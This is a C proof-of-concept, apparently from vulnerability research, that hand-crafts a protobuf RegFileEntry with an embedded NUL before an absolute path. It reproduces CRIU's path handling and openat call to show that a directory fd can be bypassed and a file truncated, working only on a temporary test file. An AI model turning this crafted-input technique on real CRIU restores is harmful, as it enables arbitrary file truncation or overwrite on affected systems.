#define _GNU_SOURCE

/* Standalone validation of the protobuf-c/path/openat primitive. */

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

#include "regfile.pb-c.h"

/*
 * Prefix of a complete RegFileEntry encoded by hand because protobuf-c's
 * packer uses strlen() and therefore cannot emit the embedded NUL in name.
 *
 *   id    = 1
 *   flags = O_WRONLY | O_TRUNC (513 on Linux)
 *   pos   = 0
 *   fown  = { uid:0, euid:0, signum:0, pid_type:0, pid:0 }
 *
 * Field 6 (name) is appended at runtime as "\0<absolute victim path>".
 */
static const uint8_t wire_prefix[] = {
	0x08, 0x01,
	0x10, 0x81, 0x04,
	0x18, 0x00,
	0x2a, 0x0a,
	0x08, 0x00, 0x10, 0x00, 0x18, 0x00, 0x20, 0x00, 0x28, 0x00,
	0x32,
};

int main(void)
{
	char tmpdir[] = "/tmp/criu-regfile-nul.XXXXXX";
	char root[256];
	char victim[256];
	uint8_t wire_entry[512];
	size_t name_len;
	size_t wire_len;
	const char *path;
	RegFileEntry *rfe;
	struct stat st;
	int rootfd = -1;
	int victimfd = -1;
	int ret = EXIT_FAILURE;

	if (!mkdtemp(tmpdir)) {
		perror("mkdtemp");
		return EXIT_FAILURE;
	}
	snprintf(root, sizeof(root), "%s/root", tmpdir);
	snprintf(victim, sizeof(victim), "%s/victim", tmpdir);

	if (mkdir(root, 0700)) {
		perror("mkdir root");
		goto out;
	}
	victimfd = open(victim, O_CREAT | O_WRONLY | O_TRUNC, 0600);
	if (victimfd < 0 || write(victimfd, "SAFE\n", 5) != 5) {
		perror("create victim");
		goto out;
	}
	close(victimfd);
	victimfd = -1;

	name_len = strlen(victim) + 1; /* leading embedded NUL plus path */
	if (name_len >= 128 ||
	    sizeof(wire_prefix) + 1 + name_len > sizeof(wire_entry)) {
		fprintf(stderr, "generated path is too long for this simple encoder\n");
		goto out;
	}
	memcpy(wire_entry, wire_prefix, sizeof(wire_prefix));
	wire_entry[sizeof(wire_prefix)] = name_len;
	wire_entry[sizeof(wire_prefix) + 1] = '\0';
	memcpy(wire_entry + sizeof(wire_prefix) + 2, victim, strlen(victim));
	wire_len = sizeof(wire_prefix) + 1 + name_len;

	rfe = reg_file_entry__unpack(NULL, wire_len, wire_entry);
	if (!rfe) {
		fprintf(stderr, "protobuf-c rejected the crafted RegFileEntry\n");
		goto out;
	}

	printf("strlen(rfe->name) = %zu\n", strlen(rfe->name));
	printf("name bytes [0..3] = %02x %02x %02x %02x\n",
	       (unsigned char)rfe->name[0], (unsigned char)rfe->name[1],
	       (unsigned char)rfe->name[2], (unsigned char)rfe->name[3]);

	/* Exact transformation from collect_one_regfile(). */
	if (rfe->name[1] == '\0')
		path = ".";
	else
		path = rfe->name + 1;

	printf("CRIU-derived path = \"%s\"\n", path);
	printf("decoded flags = %#x\n", rfe->flags);

	rootfd = open(root, O_RDONLY | O_DIRECTORY);
	if (rootfd < 0) {
		perror("open root");
		goto free_message;
	}

	/* Exact sink shape from do_open_reg_noseek_flags(). */
	victimfd = openat(rootfd, path, rfe->flags);
	if (victimfd < 0) {
		perror("openat");
		goto free_message;
	}
	close(victimfd);
	victimfd = -1;

	if (stat(victim, &st)) {
		perror("stat victim");
		goto free_message;
	}
	printf("temporary victim size after openat = %lld\n",
	       (long long)st.st_size);
	if (st.st_size != 0) {
		fprintf(stderr, "PoC failed: marker was not truncated\n");
		goto free_message;
	}

	puts("PoC succeeded: the hidden absolute path bypassed the supplied dirfd");
	ret = EXIT_SUCCESS;

free_message:
	reg_file_entry__free_unpacked(rfe, NULL);
out:
	if (victimfd >= 0)
		close(victimfd);
	if (rootfd >= 0)
		close(rootfd);
	unlink(victim);
	rmdir(root);
	rmdir(tmpdir);
	return ret;
}
